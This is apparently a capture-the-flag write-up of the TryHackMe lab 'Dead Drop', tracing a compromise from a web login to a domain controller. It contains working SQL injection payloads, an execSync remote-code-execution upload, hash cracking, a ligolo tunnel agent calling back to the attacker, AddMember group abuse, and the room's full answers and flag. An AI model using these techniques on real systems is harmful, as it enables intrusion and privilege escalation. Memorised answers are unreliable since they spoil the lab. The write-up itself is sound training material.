<div align="center">

<img src="assets/banner.svg" alt="A brick wall with one brick pulled out and an envelope inside the hole" width="100%"/>

# TryHackMe: Dead Drop (Jr Pentester Challenges): Write-up

**From a login form on a DMZ web server to the flag on the domain controller**

![room](https://img.shields.io/badge/room-Dead%20Drop-a78bfa?style=for-the-badge&labelColor=120a1f)
![flag](https://img.shields.io/badge/flag-1%20of%201-ffd166?style=for-the-badge&labelColor=120a1f)
![category](https://img.shields.io/badge/category-Web%20%7C%20Pivoting%20%7C%20Active%20Directory-2dd4bf?style=flat-square&labelColor=120a1f)
![tools](https://img.shields.io/badge/tools-john%20%7C%20jadx%20%7C%20ligolo--ng%20%7C%20BloodHound%20%7C%20evil--winrm-f4eefc?style=flat-square&labelColor=120a1f)

</div>

**Category:** Jr Pentester Challenges (Premium, ~90 min)
**Objective:** Compromise the domain controller from the DMZ web server.
**Rules of engagement:** No DoS, no social engineering, no modifying or deleting production data.

> [!IMPORTANT]
> **The whole case in one line:** a file preview that `require()`s uploaded code leads to a forgotten backup with a password hash, the SSH login finds an Android app with domain credentials inside, a ligolo tunnel reaches the internal network, and one `AddMember` right on a group nested in Domain Admins ends in the flag.

> [!NOTE]
> **About the images.** The 28 screenshots in `images/` are included as provided, in the order of the write-up, and each has a short "Figure N" note below it. The seven coloured drawings in `assets/` (the banner and Figures 1, 2, 3, 4, 23 and 33) are made by `assets/make_assets.py`. The sizes, field lengths, the date, the routes and the SID endings in them are computed by the script and checked against the text and the screenshots.

## Network Map

| Host | IP | OS |
|---|---|---|
| DEADDROP-DC | 192.168.11.100 | Windows Server (Domain Controller) |
| DEADDROP-WRK | 192.168.11.51 | Windows (Workstation) |
| WebServer | 192.168.11.200 | Linux (entry point, directly reachable via VPN) |

The internal network `192.168.11.0/24` is only reachable from the web server; the DC and workstation must be reached by pivoting.

---

## Task 2: Questions & Answers

| # | Question | Answer |
|---|---|---|
| 1 | What password grants you SSH access to the web server? | `dropsofjupiter` |
| 2 | What credentials does the company's internal mobile application contain? | `j.harris:DropsOfJupiter2026!` |
| 3 | What Active Directory permission does your domain account hold that can be abused for privilege escalation? | `AddMember` |
| 4 | What is the name of the group you target to escalate to Domain Admin? | `ITSupport-Admins` |
| 5 | What is the flag on the Domain Controller? | `THM{d34d_dr0p_d0m41n_pwn3d}` |

<div align="center">
<img src="assets/relay.svg" alt="Five questions and the five answers, each opened by the one before and grouped by the machine it came from" width="100%"/>
</div>

> **Figure 1.** The five answers as a relay. Q1 and Q2 came from the web server (a hash in a backup file and an APK in another user's folder), Q3 and Q4 from Active Directory, and Q5 from the domain controller. The second answer is the pivot: a domain username and password, hard-coded in an app, turn a foothold on a Linux machine into an account in the domain.

---

## 1. Reconnaissance

`nmap` against the web server showed only two open ports:

```
PORT   STATE SERVICE
22/tcp open  tcpwrapped
80/tcp open  tcpwrapped
```

The web app on port 80 is **DeadDrop**, a "Secure File Sharing Platform" built on Node.js/Express (session cookie `connect.sid`). It exposes:

- `GET/POST /login`
- `GET /dashboard` (session required)
- `POST /upload` (multipart, field `file`)
- `GET /preview/:filename`
- `POST /rename` (fields `oldName`, `newName`)
- `POST /delete` (field `filename`)

Directory brute-forcing (`gobuster`) with `common.txt`, several extension lists and `raft-medium-*` wordlists revealed nothing beyond the routes above, so the login page itself was the real target.

## 2. SQL Injection → Authentication Bypass

The `/login` route builds a raw SQL string with no parameterisation:

```js
const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
```

Logging in with:

```
username: admin' OR 1=1-- -
password: x
```

bypasses authentication entirely (`302` redirect to `/dashboard`).

Because the query returns 3 columns and column 2 (`username`) is echoed on the dashboard ("Logged in as ..."), a classic UNION-based injection was used to dump the `users` table:

```
username: ' UNION SELECT 1,(SELECT group_concat(username||':'||password,' , ') FROM users),3-- -
password: x
```

This dumped the full `users` table (SQLite 3.45.3):

```
admin : SuperSecretAdm1n!
svc-backup : BackupAgent2024
```

Both credentials were tested against SSH on the web server and **failed**: this was a deliberate red herring. The room's hint pointed toward finding web artifacts with gobuster instead, which also failed. The real SSH password was hidden elsewhere entirely (see next section).

<div align="center">
<img src="assets/keys.svg" alt="Three credentials tried against SSH: two from the database are refused and the one cracked from shadow.bak is accepted" width="100%"/>
</div>

> **Figure 2.** The three credentials side by side. The two from the dumped table (`admin` and `svc-backup`) are refused by SSH, and the one cracked later from `shadow.bak` (`svc-drop`) is accepted. The new account name appears only in that backup file, which is why the database dump looked like a dead end.

## 3. Remote Code Execution via the Preview Feature

Reading the application's source (`app.js`, obtained via the RCE below once it was found) confirmed the real vulnerability:

```js
// Routes: File operations
app.get('/preview/:filename', requireAuth, (req, res) => {
  ...
  if (ext === '.js') {
    try {
      delete require.cache[require.resolve(filePath)];
      const moduleExport = require(filePath);   // <-- arbitrary code execution
      ...
```

Any uploaded `.js` file is `require()`'d by the preview route, meaning whatever `module.exports` evaluates to runs **as the Node.js server process**. This gives trivial remote code execution:

```js
const {execSync}=require('child_process');
module.exports=execSync('id; hostname; ls -la /opt/app').toString();
```

Uploading this file and visiting `/preview/<name>.js` returned:

```
uid=996(node) gid=996(node) groups=996(node)
tryhackme-2404
```

confirming command execution as the `node` service account.

<div align="center">
<img src="assets/preview-rce.svg" alt="The upload and preview routes, with require() running an uploaded file and returning the id output" width="100%"/>
</div>

> **Figure 3.** The route list with the two routes that matter highlighted (`POST /upload` and `GET /preview/:filename`), and the four steps from upload to output. A preview should only read the file and show it as text. Here `require()` also executes it, with the rights of the Node.js server: `uid=996(node)`, not root.

## 4. Finding the SSH Password

Using the RCE, the application's directory was enumerated:

```
/opt/app/backup/shadow.bak   (135 bytes)
```

Reading it:

```js
module.exports=execSync('cat /opt/app/backup/shadow.bak').toString();
```

returned a single shadow-style hash:

```
svc-drop:$6$f1331af25300c7f3$7twueSf8eUyvgYnPWElPYpspGgBuYJ.TMGrPZ2OBC6pGq18ZGkkPke9S0tRlQ3EpiRLWEqhgnqkh2BOHfdCCH0:19700:0:99999:7:::
```

This is a SHA-512 crypt (`$6$`) hash for a **new** account, `svc-drop`, not previously seen. Cracking it with `john` and `rockyou.txt`:

```bash
echo 'svc-drop:$6$f1331af25300c7f3$...' > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

<div align="center">
<img src="assets/shadow-line.svg" alt="The shadow line split into user, algorithm, salt, hash and aging fields drawn to scale, with the numbers of the john run" width="100%"/>
</div>

> **Figure 4.** The one line of `shadow.bak`, drawn with every field to scale: the user, `$6$`, the 16-character salt, the 86-character hash and the aging fields. The script adds them up to 134 characters plus a newline, which is the 135 bytes of the listing. The day number `19700` is 2023-12-09. Below, the figures of the john run in Figure 5: 5000 iterations, 1160 guesses per second and 4 min 27 s, so about 310,000 guesses (computed).

![John cracking the svc-drop hash](images/01_john_crack_password.png)

> **Figure 5.** The hash is written to `/root/hash.txt` and john runs with `rockyou.txt`. It reports `sha512crypt` with an iteration count of 5000, 2 OpenMP threads, and passwords longer than 26 characters rejected. The result is `dropsofjupiter (svc-drop)`, and the last line reads `1g 0:00:04:27 DONE (2026-12-17 10:41) ... 1160p/s 1160c/s`, so the crack took 4 minutes 27 seconds.

Result:

```
dropsofjupiter    (svc-drop)
```

**Answer to Question 1:** `svc-drop : dropsofjupiter`

SSH as `svc-drop` succeeded immediately:

```bash
ssh svc-drop@192.168.11.200
```

![Successful SSH login as svc-drop](images/02_ssh_login_success.png)

> **Figure 6.** The SSH login worked on the first try, and the prompt reads `svc-drop@tryhackme-2404`. The `Last login` line (`Thu Dec 17 09:02:37 2026 from 192.168.21.27`) is from another address of the VPN range, probably an earlier session on this shared instance.

## 5. Finding the Mobile App Credentials

Inside `svc-drop`'s home directory, an Android APK was found alongside decoy/empty artifacts (a 0-byte APK and a recursive junk `home/` directory left over from another player on the shared room instance):

```bash
ls -la /home/svc-drop/
```

![Listing svc-drop home — apk, backup.tar.gz](images/03_ls_home_svcdrop_backup.png)

> **Figure 7.** `ls -la /home/svc-drop/` (`total 48`). The entries to look at are the folder `backup`, the archive `backup.tar.gz` (174 bytes), the file `deaddrop-mobile.apk` with a size of **0**, and a folder named `home`. The second command in the screenshot, `ls -la /home/svc-drop/backup/`, shows that the `backup` folder is empty.

![Confirming the local apk/backup are empty decoys](images/04_tar_backup_recursive_artifact.png)

> **Figure 8.** `tar -tzvf backup.tar.gz` lists only a `backup/` folder and a `deaddrop-mobile.apk` of 0 bytes inside it, and `ls -la /home/svc-drop/home/` shows one folder, `svc-drop`, which is the recursive junk: a copy of the home folder inside the home folder. Both candidates are empty, so the real APK had to be somewhere else.

A system-wide search for a non-empty APK located the real file:

```bash
find / -iname "*.apk" -size +1k 2>/dev/null
```

![Locating the real deaddrop-mobile.apk](images/05_find_real_apk.png)

> **Figure 9.** The `-size +1k` filter drops every empty file, so `find` prints exactly one path: `/home/ubuntu/web-server/apk/deaddrop-mobile.apk`. It belongs to the `ubuntu` user, outside the home of `svc-drop`.

![Confirming its real size (6.3 MB)](images/06_ls_real_apk_size.png)

> **Figure 10.** `ls -la` on that path shows `-rw-r--r-- 1 ubuntu ubuntu 6392031`, dated `May 9 2026`. The file is owned by `ubuntu` but readable by everyone (mode `644`), which is why `svc-drop` can copy it.

The APK was pulled to the attacker machine with `scp`:

```bash
scp svc-drop@192.168.11.200:/home/ubuntu/web-server/apk/deaddrop-mobile.apk /root/deaddrop-mobile.apk
```

![Copying the APK via scp](images/07_scp_apk_to_attackbox.png)

> **Figure 11.** The copy runs in the third terminal tab, which is the AttackBox (`root@ip-10-129-87-48`). It asks for the `svc-drop` password and ends with `100% 6242KB 7.9MB/s 00:00`. The 6242 KB are the 6392031 bytes of Figure 10, divided by 1024.

...and decompiled with **jadx-gui**:

```bash
jadx-gui /root/deaddrop-mobile.apk
```

![jadx-gui loaded with the APK](images/08_jadx_gui_opened.png)

> **Figure 12.** jadx-gui with `deaddrop-mobile.apk` loaded. The tree has Inputs (Files, Scripts), Source code, Resources, APK signature and Summary, and the status bar says `1 warnings`. The top right says a newer jadx version (1.5.7) is available.

![Source code tree](images/09_jadx_source_code_tree.png)

> **Figure 13.** The Source code node opened: `android.support.v4`, `androidx`, `com`, `kotlin`, `kotlinx.coroutines` and `org`. The app's own code is under `com`, the rest are libraries.

![com.deaddrop.mobile package expanded](images/10_jadx_package_expanded.png)

> **Figure 14.** `com` opened, with the package `deaddrop.mobile` and the library package `google`. Most of the names in `deaddrop.mobile` (`anim`, `animator`, `attr`, `bool`, `dimen`, `integer`, `interpolator`, `plurals`) look like Android resource classes, so the two that stand out are `MainActivity` and `Config`.

Inside `com.deaddrop.mobile.Config`, the hardcoded production configuration was found:

![Config.java — hardcoded internal API credentials](images/11_config_java_credentials.png)

> **Figure 15.** The class `Config` in jadx. The comment on line 3 says it was `loaded from: classes3.dex`, and lines 5 to 8 are four `public static final String` constants: the API endpoint, the default password, the default username and the environment. The left tree shows the same four fields plus the private constructor.

```java
public static final String API_ENDPOINT = "http://internal.tryhackme.loc/api/v1";
public static final String DEFAULT_PASSWORD = "DropsOfJupiter2026!";
public static final String DEFAULT_USERNAME = "j.harris";
public static final String ENVIRONMENT = "production";
```

**Answer to Question 2:** `j.harris:DropsOfJupiter2026!`

This also revealed the internal domain name: `tryhackme.loc` (actual AD domain confirmed later as `deaddrop.loc`).

## 6. Pivoting into the Internal Network with ligolo-ng

The AttackBox could not reach the DC (`192.168.11.100`) directly, only the web server. A `ligolo-ng` tunnel was built through the compromised web server:

**On the attacker side**, start the proxy and create the tun interface:

```bash
ligolo-proxy -selfcert
```

![ligolo-proxy started, listening on :11601](images/12_ligolo_proxy_started.png)

> **Figure 16.** First `find / -iname "*ligolo*agent*"` locates the agent binary at `/usr/local/bin/ligolo-agent`. Then `ligolo-proxy -selfcert` creates a new `ligolo-ng.yaml`, enables the web UI (with the default login `ligolo:password`, which the tool warns about) and listens on `0.0.0.0:11601`. The tool version is 0.9.2.

```bash
sudo ip tuntap add user root mode tun ligolo
sudo ip link set ligolo up
sudo ip route add 192.168.11.0/24 dev ligolo
sudo ip route add 192.168.11.200/32 dev tun0   # keep the webserver itself reachable directly
```

![tuntap interface + routes configured](images/13_ligolo_tuntap_route.png)

> **Figure 17.** The first two commands: the `ligolo` interface is created as a tun device and brought up. Both finish without output, which is how `ip` reports success.

![Route exceptions and exiting the SSH session](images/14_route_add_tun0_exit.png)

> **Figure 18.** The same terminal one step later, with all four commands: the two above and then the two routes, `192.168.11.0/24` through `ligolo` and `192.168.11.200/32` through `tun0`.

**On the web server**, the ligolo agent binary was copied over and executed:

```bash
scp /usr/local/bin/ligolo-agent svc-drop@192.168.11.200:/tmp/agent
```

![Copying the ligolo agent to the web server](images/15_scp_agent_to_webserver.png)

> **Figure 19.** The top lines are the end of the SSH session (`exit`, `logout`, `Connection to 192.168.11.200 closed`). Then the `scp` of the agent from the AttackBox: `ligolo-agent 100% 6996KB 6.7MB/s 00:01`, stored as `/tmp/agent`.

```bash
ssh svc-drop@192.168.11.200
chmod +x /tmp/agent
/tmp/agent -connect 192.168.21.18:11601 -ignore-cert
```

![Agent connection established](images/16_agent_connection_established.png)

> **Figure 20.** On the web server (`svc-drop@tryhackme-2404`): `chmod +x /tmp/agent`, then the agent connects to `192.168.21.18:11601`. It warns that certificate validation is disabled (that is the `-ignore-cert` switch) and prints `Connection established`.

Back on the proxy console:

```
session
> 1 - svc-drop@tryhackme-2404
start
```

![Agent joined, session selected](images/17_ligolo_session_agent_joined.png)

> **Figure 21.** In the ligolo console a shell command was typed by mistake (`sudo ip tuntap add ...`), and the console answers `error: unknown command, try 'help'`. It was meant for a normal terminal, so it is harmless here. Right after, `Agent joined` appears with the id `02ffff550af3`, the name `svc-drop@tryhackme-2404` and the remote address `192.168.11.200:56530`, and `session` offers the same entry.

![Tunnel started](images/18_ligolo_tunnel_started.png)

> **Figure 22.** After choosing the session the prompt becomes `[Agent : svc-drop@tryhackme-2404] »`, and `start` prints `Starting tunnel to svc-drop@tryhackme-2404 (02ffff550af3)`.

<div align="center">
<img src="assets/pivot.svg" alt="Three zones: the attackbox, the web server running the ligolo agent, and the internal network behind it, with the route table" width="100%"/>
</div>

> **Figure 23.** The whole pivot in one picture. SSH reaches the web server directly, while the agent on it calls out to the proxy on port 11601, and that call becomes the tunnel to the internal network. The two routes decide where traffic goes: the `/32` for `192.168.11.200` is more specific, so SSH to the web server keeps using `tun0`, and everything else in the `/24` (the DC and the workstation) goes through `ligolo`. The script works out the winning route for each address.

The DC was now reachable:

```bash
ping -c 3 192.168.11.100
```

![Successful ping to the DC through the tunnel](images/19_ping_dc_success.png)

> **Figure 24.** The file is named `19_ping_dc_success.png`, but the screenshot does not show a ping. It shows `which ligolo-proxy` answering `/usr/local/bin/ligolo-proxy`, and `ls /usr/share/ | grep -i ligolo` printing nothing, that is, a check of where the tool is installed. The ping to the DC itself is not in a screenshot, but the nmap scan of the DC in Figure 25 ran through the tunnel and answered.

## 7. Enumerating the Domain Controller

```bash
nmap -sC -sV -p 88,135,139,389,445,464,593,636,3268,3269,5985 192.168.11.100
```

![Full nmap scan of DEADDROP-DC](images/20_nmap_dc_full_scan.png)

> **Figure 25.** All eleven ports are open: Kerberos (88), RPC (135), NetBIOS (139), LDAP (389 and 3268, domain `deaddrop.loc`), SMB (445), kpasswd (464), RPC over HTTP (593), the two LDAPS ports (636 and 3269) and WinRM (5985, `Microsoft HTTPAPI httpd 2.0`). The host script results name the machine `DEADDROP-DC` and say that SMB message signing is enabled and required. The scan took 52.98 seconds.

Confirmed: domain `deaddrop.loc`, hostname `DEADDROP-DC`, and **WinRM open on 5985**, meaning the `j.harris` credentials recovered from the APK could be used directly for remote management, no exploit needed.

## 8. Privilege Escalation Path: two ways to find it

### Method A: BloodHound (graphical)

Active Directory data was collected with `bloodhound-python`, authenticating as `j.harris`:

```bash
bloodhound-python -d deaddrop.loc -u j.harris -p 'DropsOfJupiter2026!' -ns 192.168.11.100 -c all
```

![bloodhound-python collecting AD data](images/21_bloodhound_python_collection.png)

> **Figure 26.** The collector finds 1 domain, 2 computers, 8 users, 55 groups, 2 GPOs, 9 OUs, 22 containers and 0 trusts, and finishes in 20 seconds. It first fails to get a Kerberos ticket (the name `deaddrop-dc.deaddrop.loc` does not resolve) and falls back to NTLM, which works. The banner of the tool says `BloodHound LEGACY (BloodHound 4.2 and 4.3)`; the compatibility note below describes the import problem the author met, which the screenshots do not show.

![Resulting JSON collection files](images/22_bloodhound_json_files.png)

> **Figure 27.** The collection produced seven JSON files with the prefix `20261217122539`: computers (6883 bytes), containers (28295), domains (3501), GPOs (3944), groups (86084), OUs (13355) and users (18508). The groups file is the biggest, matching the 55 groups.

> **Compatibility note:** the installed `bloodhound-python` collector writes the newer BloodHound CE JSON schema (top-level key `"data"`, `ObjectIdentifier`/`ObjectType` member lists, no `AceType` field), while the AttackBox ships the older **BloodHound Legacy** GUI (Neo4j 4.4) together with the old `bloodhound-import` (0.0.9) importer, which expects the pre-CE schema. Importing the raw files silently inserted 0 nodes. A small Python transform script was written to re-wrap each file (`data` → `<type>`, unwrap `{"Collected","Results"}` membership lists into `MemberId`/`MemberType` pairs, backfill `AceType` from `RightName`, and alias `GUID`→`Guid`) before importing with `bloodhound-import -du neo4j -dp neo4j -p 7687 <files>`. After the fix, all 78 nodes (8 users, 55 groups, 2 computers, 1 domain, etc.) imported cleanly.

After import, the database was fully populated:

![BloodHound DB stats after a successful import](images/28_bloodhound_db_stats.png)

> **Figure 28.** The Database Info tab: `bolt://localhost:7687`, user `neo4j`, 513 relationships and 479 ACLs. The on-prem objects are 8 users, 55 groups, 2 computers, 11 OUs, 4 GPOs and 1 domain. Those counts add up to 81, a little more than the 78 nodes in the note above, and I did not chase the difference.

Searching for `j.harris` and expanding his relationships showed the full escalation path at a glance:

![BloodHound graph: j.harris → ITSupport-Admins → Domain Admins](images/26_bloodhound_graph_path.png)

> **Figure 29.** The graph has two green user icons (their names are not drawn) and two group nodes, `ITSUPPORT-ADMINS@DEADDROP.LOC` and `DOMAIN ADMINS@DEADDROP.LOC` (the second has the Tier Zero crown). One user is linked to `ITSUPPORT-ADMINS`, which is linked to `DOMAIN ADMINS`, and a second user is linked to `DOMAIN ADMINS` directly.

Pulling up `j.harris`'s **Outbound Object Control** edges confirmed the exact abusable right and every group it applies to:

![AddMember edges from j.harris fanning out to privileged groups](images/27_bloodhound_addmember_fanout.png)

> **Figure 30.** Fourteen `AddMember` edges leave the same account and fan out to groups such as `ITSUPPORT-ADMINS` (the green, highlighted edge), `DOMAIN ADMINS`, `ENTERPRISE ADMINS`, `SCHEMA ADMINS`, `ADMINISTRATORS`, `ACCOUNT OPERATORS` and `BACKUP OPERATORS`. Because `j.harris` was already a Domain Admin on this instance (Figure 31), many of these edges probably come from that membership, which is why the direct entry in Figure 32 matters.

`j.harris` holds `AddMember` on `ITSupport-Admins` (among other groups), and `ITSupport-Admins` is nested inside `Domain Admins`, making this the escalation path.

### Method B: Manual enumeration via WinRM / PowerShell (no BloodHound required)

```bash
evil-winrm -i 192.168.11.100 -u j.harris -p 'DropsOfJupiter2026!'
```

```powershell
whoami /groups
```

![whoami /groups — j.harris is already a member of Domain Admins and ITSupport-Admins](images/24_whoami_groups_domain_admins.png)

> **Figure 31.** `whoami /groups` lists `BUILTIN\Administrators` (marked `Group owner`), `DEADDROP\Domain Admins` (SID ending in `-512`) and `DEADDROP\ITSupport-Admins` (ending in `-1104`), and the `High Mandatory Level` label, which means an elevated token. The `-512` is the fixed ending of the Domain Admins group. `-1104` is a number above 1000, so the group was created by someone in this domain.

(On this shared room instance, another concurrent player had already carried out the escalation, so `j.harris` was already a `Domain Admin`. The underlying permission was still confirmed directly:)

```powershell
Import-Module ActiveDirectory
Set-Location AD:
(Get-Acl (Get-ADGroup "ITSupport-Admins").DistinguishedName).Access | Where-Object {$_.IdentityReference -like "*j.harris*"}
```

![ACE showing WriteProperty on the member attribute (AddMember) for j.harris](images/25_acl_addmember_right.png)

> **Figure 32.** The only access entry on `ITSupport-Admins` for `j.harris`: `WriteProperty`, `AccessControlType: Allow`, `IsInherited: False`, with the `ObjectType` GUID `bf9679c0-0de6-11d0-a285-00aa003049e2`. `ObjectFlags: ObjectAceTypePresent` says that the right is limited to that one attribute. `IsInherited: False` means the entry was set on this group directly.

```
ActiveDirectoryRights : WriteProperty
ObjectType            : bf9679c0-0de6-11d0-a285-00aa003049e2   (the AD "member" attribute GUID)
AccessControlType      : Allow
IdentityReference      : DEADDROP\j.harris
```

`WriteProperty` on the `member` attribute GUID is exactly what BloodHound labels **AddMember**: `j.harris` can add arbitrary principals (including himself) into `ITSupport-Admins`, which is a member of `Domain Admins`.

**Answer to Question 3:** `AddMember`
**Answer to Question 4:** `ITSupport-Admins`

<div align="center">
<img src="assets/ace-to-da.svg" alt="An access control entry that allows writing the member attribute, the AddMember right, the ITSupport-Admins group and Domain Admins" width="100%"/>
</div>

> **Figure 33.** The chain in four boxes: the access entry of Figure 32, what its GUID means (the `member` attribute, so write access to the member list is `AddMember`), the group it applies to (RID 1104) and the group that contains it (Domain Admins, RID 512). The RIDs are read from the SIDs of Figure 31. At the bottom are the three steps of the real escalation from the next paragraph.

In a fresh instance (no prior player), the escalation itself would simply be:

```powershell
Add-ADGroupMember -Identity "ITSupport-Admins" -Members "j.harris"
```

...followed by a fresh logon/ticket to pick up the new group membership, which the Domain Admins nesting then grants.

## 9. Capturing the Flag

With Domain Admin–equivalent rights confirmed, the flag was located directly via the existing WinRM session:

```powershell
Get-ChildItem -Path "C:\Users" -Filter *.txt -Recurse -ErrorAction SilentlyContinue | Select-String -Pattern "THM"
```

![Flag retrieved from Administrator's Desktop](images/23_winrm_flag_found.png)

> **Figure 34.** Evil-WinRM v4.1 connects (`Connection successful`) and the prompt is `PS C:\Users\j.harris\Documents>`. The search finds a single line, in `C:\Users\Administrator\Desktop\flag.txt`, which a normal user could not read without the group rights above. The terminal has six tabs open at this point, one for each stage of the work.

```
C:\Users\Administrator\Desktop\flag.txt:1:THM{d34d_dr0p_d0m41n_pwn3d}
```

**Answer to Question 5:** `THM{d34d_dr0p_d0m41n_pwn3d}`

---

## Summary of the Attack Chain

1. **SQL injection** in `/login` (`admin' OR 1=1-- -`) bypasses authentication entirely.
2. The dumped `users` table (`admin`, `svc-backup`) is a decoy: neither account has SSH access.
3. **Unrestricted file upload + `require()`-based preview** (`/preview/*.js`) gives RCE as the `node` service account on the web server.
4. RCE is used to read `/opt/app/backup/shadow.bak`, exposing a SHA-512 crypt hash for a previously-unknown account, `svc-drop`.
5. Cracking the hash with `john`/`rockyou.txt` yields `dropsofjupiter` → real SSH access to the web server (**Q1**).
6. On the web server, a legitimate Android APK (`deaddrop-mobile.apk`) is found outside the home directory; decompiling it with `jadx` exposes hardcoded production AD credentials for `j.harris` (**Q2**).
7. `ligolo-ng` pivots attacker traffic for `192.168.11.0/24` through the compromised web server, exposing the DC and workstation.
8. `j.harris`'s AD permissions are enumerated, via **BloodHound** (graphically) and independently via **PowerShell ACL queries over WinRM**, revealing an `AddMember` right (**Q3**) on `ITSupport-Admins` (**Q4**), which nests into `Domain Admins`.
9. With Domain Admin rights, the flag on the DC's Administrator desktop is retrieved (**Q5**).

## Tools Used

`nmap`, `gobuster`, `curl`, `john` + `rockyou.txt`, `jadx-gui`, `ligolo-ng`, `bloodhound-python`, `neo4j` + BloodHound Legacy, `evil-winrm`, PowerShell / Active Directory module.

> [!WARNING]
> Dead Drop is a TryHackMe training environment. Use these techniques only on systems you are authorised to test.

---

<div align="center">

**exploitcartel ⚡ the best hiding place is a forgotten folder**

</div>
